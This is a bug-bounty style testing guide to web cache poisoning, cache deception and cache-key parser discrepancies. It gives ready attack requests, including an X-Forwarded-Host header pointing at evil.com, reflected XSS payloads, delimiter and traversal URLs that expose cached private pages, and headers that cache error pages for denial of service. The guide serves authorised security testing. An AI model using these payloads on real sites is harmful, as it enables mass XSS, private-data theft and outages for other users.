# Web Cache Poisoning & Cache Deception

## Overview
Cache poisoning forces the cache to store a malicious response served to other users. Cache deception tricks the cache into storing a victim's private data accessible to the attacker.

---

## Why It Happens
**Poisoning**: Cache keys don't include all request components that affect the response (unkeyed inputs: headers, query parameters, cookies).

**Deception**: Cache rules based on URL extension/path, not content type; private responses cached as public.

---

## Testing Mindset
- Cache poisoning targets *other users* — your malicious response gets cached and served to everyone
- Cache deception targets *you reading another user's cached data*
- The Vary header and Cache-Control tell you what the cache considers unique — anything outside that is an "unkeyed input"
- Look for responses that: echo request headers, include query params, or include origin-specific content
- Always use Param Miner to find unkeyed parameters

---

## Where To Test
- CDN-fronted applications (Cloudflare, Fastly, Akamai, Varnish)
- Any page with caching headers (`Cache-Control: public`, `X-Cache: HIT`)
- Static-looking paths on dynamic apps
- Shared resources: homepage, login page, public product pages

---

## Testing Methodology — Cache Poisoning

### Step 1 — Detect Caching
```
X-Cache: HIT        → cached
X-Cache: MISS       → not cached (yet)
Age: 120            → cached 120 seconds ago
CF-Cache-Status: HIT
```
Send the same request twice — if the second response is faster and has `X-Cache: HIT`, caching is active.

### Step 2 — Find Unkeyed Inputs (Param Miner)
Unkeyed inputs are request components that affect the response but are NOT part of the cache key:
- Run Burp Param Miner → "Guess headers" on target
- Common unkeyed headers: `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-For`

### Step 3 — Test Unkeyed Header Injection
If `X-Forwarded-Host` is reflected in the response (e.g., in canonical URLs, JS includes, or redirects):
```
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
```
If the response includes `evil.com` and is cached → other users receive a response pointing to `evil.com`.

### Step 4 — Exploit: Cache Poisoning for XSS
If an unkeyed parameter is reflected without encoding:
```
GET /?utm_source="><script>alert(1)</script> HTTP/1.1
Host: target.com
```
If `utm_source` is unkeyed but reflected in the response → the cached response serves XSS to all subsequent visitors.

### Step 5 — Confirm Poisoning
1. Send the malicious request
2. Immediately send a clean request (no malicious parameter)
3. Does the clean request receive the poisoned response?
4. If yes → cache poisoning confirmed

### Step 6 — Cache Buster
Add a cache buster to avoid poisoning live production cache during testing:
```
GET /?cb=unique_test_value&evil=<script>...</script>
```
This ensures your test payload is in a cache entry that only you will request.

---

## Testing Methodology — Cache Deception

### Step 1 — Understand the Attack
1. Attacker sends: `GET /account/settings/evil.css` to victim
2. Victim's browser fetches this URL (via phishing/CSRF)
3. Backend ignores the path suffix and returns account settings
4. Cache sees `.css` → caches it (thinking it's a static file)
5. Attacker fetches `/account/settings/evil.css` → gets victim's cached response

### Step 2 — Find Cacheable Path Patterns
Test if appending static extensions causes the response to be cached:
```
GET /account → 200, no caching
GET /account/test.css → 200, cached?
GET /account/test.js → 200, cached?
GET /account/test.png → 200, cached?
```
Watch for `X-Cache: HIT` on second request.

### Step 3 — Test Path Delimiter Discrepancies
```
GET /account.css           → cached?
GET /account;test.css      → cached?
GET /accounttest.css       → cached?
GET /account%2Ftest.css    → cached?
GET /account%3Ftest.css    → cached?
GET /account%23test.css    → cached?
```

### Step 4 — Test Static Directory Prefix
Origin normalization:
```
GET /static/../account → backend resolves to /account but cache stores as /static/../account (static path)
GET /assets/..%2Faccount → URL-encoded traversal
```

---

## Testing Methodology — Cache Key Parser Discrepancies ("Gotta Cache 'em All")

The cache and the origin parse the same URL differently. The cache computes its key from one interpretation of the path; the origin resolves a different resource. Exploit the gap to store a response under a key you control, or under a victim's key. This is the delimiter / normalization / encoding methodology from PortSwigger's 2024 DEF CON 32 research.

### Step 7 — Build a Baseline (R0)
- Pick a **non-cacheable, dynamic** response for deception/discrepancy hunting (e.g. `/account`, returns `Cache-Control: no-store` or `X-Cache: MISS` every time). This is R0.
- For cache-side / poisoning work instead pick a **cacheable** response (static asset or a page that returns `X-Cache: HIT` on the second hit).
- Always append a unique cache buster so each probe lands in its own key: `?cb=<rand>`.

### Step 8 — Origin-Side Delimiter Discovery
An origin-side delimiter truncates the path at the origin so a *different* resource is served, while the cache keys on the full (longer) path. Append a candidate delimiter + random suffix to R0 and watch whether the origin still returns R0's content (delimiter truncated it) AND whether the cache now stores it:
```
GET /account                 → R0 (dynamic, not cached)        baseline
GET /account<rand>           → 404 / different                 (control: no delimiter)
GET /account;<rand>          → R0 content  (Spring matrix var ; truncates)
GET /account.css             → R0 content  (Rails format suffix . truncates)
GET /account%00<rand>        → R0 content  (OpenLiteSpeed null truncation)
GET /account%0a<rand>        → R0 content  (Nginx rewrite newline truncation)
GET /account%09<rand>        → R0 content  (tab)
GET /account%0d<rand>        → R0 content  (CR)
GET /account%20<rand>        → R0 content  (space)
GET /account%23<rand>        → R0 content  (# fragment at origin)
GET /account%3f<rand>        → R0 content  (re-decoded ? )
```
**Decision rule:** same body as R0 (origin truncated) + `X-Cache: HIT` on replay (cache kept the long key) = exploitable discrepancy.

### Step 9 — Fuzz the Full Delimiter Set
Don't guess — brute the entire byte range raw AND percent-encoded:
- Burp Intruder, Sniper on the injected position right after the base path:
```
GET /account§x§<rand> HTTP/1.1
```
- Payload set 1: raw bytes `0x00`–`0xff` (Intruder "Brute forcer" / numbers as chars, or a 0x00-0xff list).
- Payload set 2: percent-encoded `%00`–`%ff`.
- Flag any payload where the response matches R0 (origin truncated) but the status/length differs from the no-delimiter control.
- Param Miner → "Bulk scan → fathom cache poisoning / normalization" automates much of this.

### Step 10 — Cache-Side Delimiters
Caches usually only treat `?` as the key/query boundary — but some honor extra delimiters, letting you shrink the *cache* key below what the origin sees. Use a **cacheable** baseline:
```
GET /static/main.js?foo=bar      → cached under key incl. ?foo=bar
GET /static/main.js;foo=bar      → does cache strip at ; and key only /static/main.js ?
GET /static/main.js#foo=bar      → does cache key stop at # ?
```
If the cache keys on a shorter string than the origin uses, you can poison the shorter key with origin content controlled by the longer suffix.

### Step 11 — Encoding / Decoding Discrepancies
The cache and origin may encode/decode differently before keying:
- **Per-character encoding**: encode individual path chars and see if the cache treats the encoded and decoded forms as the same key while the origin still resolves the route:
```
GET /%68%6f%6d%65      → origin resolves /home; does cache key on the encoded bytes?
```
- **Proxy re-decoding**: a front proxy decodes once, the cache keys on the decoded value:
```
%3F → ?     /path%3Fx=1  → origin sees /path?x=1
%23 → #     /path%23x    → origin sees /path#x
%2F → /     /path%2Fsub
%5C → \     /path%5Csub
```
- Test single vs double encoding (`%253F`) — layered proxies decode a different number of times.

### Step 12 — Dot-Segment Normalization
If the cache normalizes `../` but the origin doesn't (or vice-versa), the keyed path and the served path diverge:
```
GET /aaa/../home             → cache keys /aaa/../home, origin serves /home
GET /%2e%2e/home             → encoded dot-segment
GET /aaa/%2e%2e/home
GET /aaa%2f..%2fhome
GET /aaa/..%5chome           → backslash traversal
GET /aaa\..\home             → IIS/.NET backslash normalization
```
IIS treats `\` as `/`: `/aaa\..\home` normalizes to `/home` on the origin while the cache keys the literal backslash string.

---

## Testing Methodology — Web Cache Deception (Delimiter Variants)

### Step 13 — Match the Cache's Static Rule Type
Caches decide "static → cache it" by one of three rule types. Craft the payload to the rule in play:

**Static extension rule** (cache caches `.css`, `.js`, `.png`…). Use a delimiter so the origin serves the dynamic page but the URL still ends in a cached extension:
```
GET /myAccount;%2e css        → origin truncates at ; → /myAccount; cache sees .css
GET /myAccount;foo.css
GET /myAccount%23foo.css      → # at origin, .css at cache
GET /api/me.css
```

**Static directory rule** (cache caches everything under `/static/`, `/assets/`, `/resources/`). Traverse back out at the origin while the cache keeps the static prefix:
```
GET /static/..%2fmyAccount
GET /resources/%2e%2e/myAccount
GET /<dynamic>;%2e%2e/static/   → delimiter + traversal into the static dir
GET /assets/..%2f..%2faccount
```

**Static file rule** (cache caches specific known filenames: `/robots.txt`, `/favicon.ico`, `/index.html`, `/sitemap.xml`). Map the dynamic page onto one of these via a delimiter:
```
GET /myAccount;%2f%2e%2e%2frobots.txt
GET /myAccount%23%2f%2e%2e%2ffavicon.ico
```

### Step 14 — Encoded `#` and Chained-Proxy Misparse
- Encoded fragment makes the origin stop parsing but the cache keep the suffix:
```
GET /account%23.css
GET /account%2523.css        (double-encoded for a decode-once proxy)
```
- **Chained proxies**: when two caches/proxies sit in line, each may parse a different delimiter. Send one payload carrying two delimiters (`;` for proxy A, `.` for proxy B) and observe which layer caches. Diff the `X-Cache`/`Age` of each hop (Fastly `X-Served-By` lists hops).

---

## Testing Methodology — Web Cache Poisoning via Key Normalization

### Step 15 — Normalization Poisoning
Store a response for a *different* path than the cache thinks it is keying. The cache normalizes the key to a high-value path; the origin serves attacker-chosen content:
```
# Serve backend path content under a poisoned (victim) key:
GET /<Backend_Path>..%2f<Poisoned_Path>
GET /resources/..%2f..%2findex.html
# Back-end delimiter: origin truncates, cache keys the normalized victim path
GET /<Poisoned_Path>;%2e%2e%2f<Backend_Path>
# Front-end delimiter variant: front proxy normalizes before the cache keys
GET /<Poisoned_Path>%23%2e%2e%2f<Backend_Path>
```
Goal: pick `<Backend_Path>` to be something attacker-influenced (reflects an unkeyed header, returns a redirect you control, or an endpoint that echoes input) and `<Poisoned_Path>` to be a high-traffic victim key (`/`, `/home`, `/main.js`).

### Step 16 — Hash Fragmentation Across CDNs
Some CDNs strip at `#`, others treat it literally in the key. Use it to desync key vs served content:
```
GET /home%23/../main.js
GET /main.js%23aaa
```

### Step 17 — "Cache-What-Where" Escalation
Turn an otherwise low/unexploitable primitive into a stored, mass-served one by choosing *where* it lands in the cache:
- **Self-XSS → stored XSS**: you can only inject script into your own `/account` response, but a delimiter discrepancy lets that response be cached under `/home` or `/main.js` → served to every visitor.
- **Header-driven redirect → open redirect at scale**: an `X-Forwarded-Host`/`Host`-driven redirect in a dynamic page, stored under `/` via normalization, redirects all users.
- Workflow: (1) find the discrepancy (Steps 8–12), (2) find the *content* primitive (reflected input / redirect / self-XSS), (3) combine so the primitive's response is keyed under a victim path, (4) confirm a clean request to the victim path returns the poisoned body.

### Step 18 — CPDoS (Cache-Poisoned Denial of Service)
Poison a victim key with an *error* instead of content:
- **HHO** (HTTP Header Oversize): send an oversized unkeyed header → origin returns `400`, error gets cached for the clean key → page down for everyone.
- **HMC** (HTTP Method Override): `X-HTTP-Method-Override: POST` → cached `405`.
- **HMO** (HTTP Meta Character): inject `\n`/control char in an unkeyed header → cached `400`.
- Confirm by requesting the clean key and receiving the cached error with `X-Cache: HIT`.

---

## Filter / WAF / Validation Bypass

Cache poisoning *is* a parser-discrepancy game — the "bypass" is making the cache and the origin disagree about the key or the content.

- **Unkeyed-input smuggling**: push the payload through headers the cache ignores but the origin reflects (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Host`, `X-Original-URL`).
- **Cache-key normalization gaps**: casing (`/Path`), trailing slash, duplicate params, param order, and encoded delimiters (`%23`, `%3f`, `%2e`) that one side decodes and the other does not.
- **Delimiter discrepancies**: `;`, `,`, `\n`, `%00`, and matrix params that truncate the key on one side only.
- **Static-extension deception**: append `/nonexistent.css`, `/x.js`, `;.css`, `%2e%2ejs` so the cache stores an authenticated page under a "static" rule.
- **WAF evasion on the injected value**: once a reflected unkeyed header is found, apply the target vuln's own evasion (XSS/open-redirect encoding) inside it.
- **Cache-buster hygiene**: during testing use a unique param so you never serve a poisoned response to real users.

---

## Practical Test Cases

**Poisoning:**
- `X-Forwarded-Host: evil.com` → reflected in response + cached?
- `?xss="><img src=x onerror=alert(1)>` as unkeyed param → cached?
- `X-Forwarded-Scheme: https` → causes redirect? Cached?
- `X-Original-URL: /admin` → routed to admin? Cached?

**Deception:**
- `GET /api/user/me.js` → returns my user data? Cached?
- `GET /account/settings/wcd.css` → returns account page? Cached?
- `GET /profile;random.js` → profile data cached as static?

**Parser discrepancy (delimiters):**
- `GET /account;cb=1` → origin serves account (Spring matrix var truncation), cached?
- `GET /account.css?cb=1` → Rails format suffix truncates, cached as static?
- `GET /account%00cb?cb=1` → OpenLiteSpeed null truncation, cached?
- `GET /account%0acb?cb=1` → Nginx newline rewrite truncation, cached?
- `GET /myAccount;%2e css` → static extension rule deception
- `GET /static/..%2fmyAccount` → static directory rule deception
- `GET /myAccount%23%2f%2e%2e%2frobots.txt` → static file rule deception
- `GET /aaa/../home` and `GET /%2e%2e/home` → dot-segment key desync
- `GET /aaa\..\home` → IIS backslash normalization desync
- `GET /%68%6f%6d%65` → encoded path; cache vs origin key mismatch

**Poisoning / CPDoS:**
- `GET /resources/..%2f..%2findex.html` → normalization poisoning
- `GET /home%23/../main.js` → hash fragmentation desync across CDN
- Self-XSS response stored under `/home` or `/main.js` (cache-what-where)
- Oversized header → `400` cached for clean key (CPDoS HHO)
- `X-HTTP-Method-Override: POST` → `405` cached (CPDoS HMC)

---

## Burp Suite Testing

- **Param Miner**: "Guess headers" and "Guess query params" — finds unkeyed inputs
- **Repeater**: test and confirm cache behavior manually
- **Logger**: track `X-Cache`, `Age`, `CF-Cache-Status` headers

---

## Automation Ideas

- Param Miner (Burp) — mandatory first step; use its "Bulk scan → fathom cache poisoning / cache normalization" to auto-fuzz delimiters and normalization
- `HExHTTP` — automated header/cache analysis incl. delimiter discrepancies and CPDoS detection:
  ```bash
  python3 hexhttp.py -u https://target.com/
  ```
- `web-cache-vulnerability-scanner` (wcvs) — automated cache poisoning detection
- Intruder brute of `0x00-0xff` raw + `%00-%ff` encoded at the delimiter position (see Step 9)
- Nuclei: no great built-in templates for parser discrepancies; manual/Param Miner preferred

---

## Common Developer Mistakes

- **Poisoning**: reflecting unkeyed headers (e.g., `X-Forwarded-Host`) in response without including them in cache key
- **Poisoning**: `Vary` header not set despite response varying by `Accept-Language` or other headers
- **Deception**: CDN caches based on file extension regardless of actual content type
- **Deception**: `Cache-Control: no-store` missing from private pages

---

## Real Bug Bounty Scenarios

- **XSS via cache poisoning**: `X-Forwarded-Host` reflected in JS `src` tag → cache poisoned → XSS served to all users of the page
- **Open redirect via cache poisoning**: `X-Forwarded-Scheme` unkeyed → change scheme to `http` → cached redirect to downgraded URL
- **Cache deception on account page**: `GET /account/wcd.css` returns full account settings including API key → attacker tricks victim into visiting URL → cached → attacker fetches

---

## Chaining Opportunities

- **Cache Poisoning + XSS → Session Theft at Scale**
- **Cache Poisoning + Open Redirect**
- **Cache Poisoning + CSRF**: serve forged forms from cached pages
- **Cache Deception + IDOR**: cache another user's private response
- **Cache Deception + Information Disclosure**: read victim's account data
- **Parser discrepancy + Self-XSS → Mass Stored XSS**: "cache-what-where" stores a self-only payload under `/home` or `/main.js`
- **Normalization Poisoning + Header-driven Redirect → Open Redirect at scale**
- **Delimiter deception + robots.txt/favicon rule**: map any dynamic page onto an always-cached static filename
- **CPDoS + brand damage**: cached `400`/`405` takes a high-traffic page offline for all users

---

## Reporting Notes

- **Impact**: cache poisoning = affects all users of the cached page (mass XSS); cache deception = private data exposure
- **Evidence**: request showing poisoning + clean request receiving poisoned response; cache HIT header on both
- **Severity**: P1 for cache poisoning → XSS on high-traffic page; P2 for cache deception with PII

---

## References

- [PortSwigger Web Cache Poisoning](https://portswigger.net/web-security/web-cache-poisoning)
- [PortSwigger Web Cache Deception](https://portswigger.net/web-security/web-cache-deception)
- [Gotta Cache 'em All (PortSwigger / DEF CON 32, 2024)](https://portswigger.net/research/gotta-cache-em-all)
- [Param Miner](https://github.com/PortSwigger/param-miner)
- [HExHTTP](https://github.com/c-f/hexhttp)
- [web-cache-vulnerability-scanner (wcvs)](https://github.com/Hackmanit/web-cache-vulnerability-scanner)
- [CPDoS research](https://cpdos.org/)
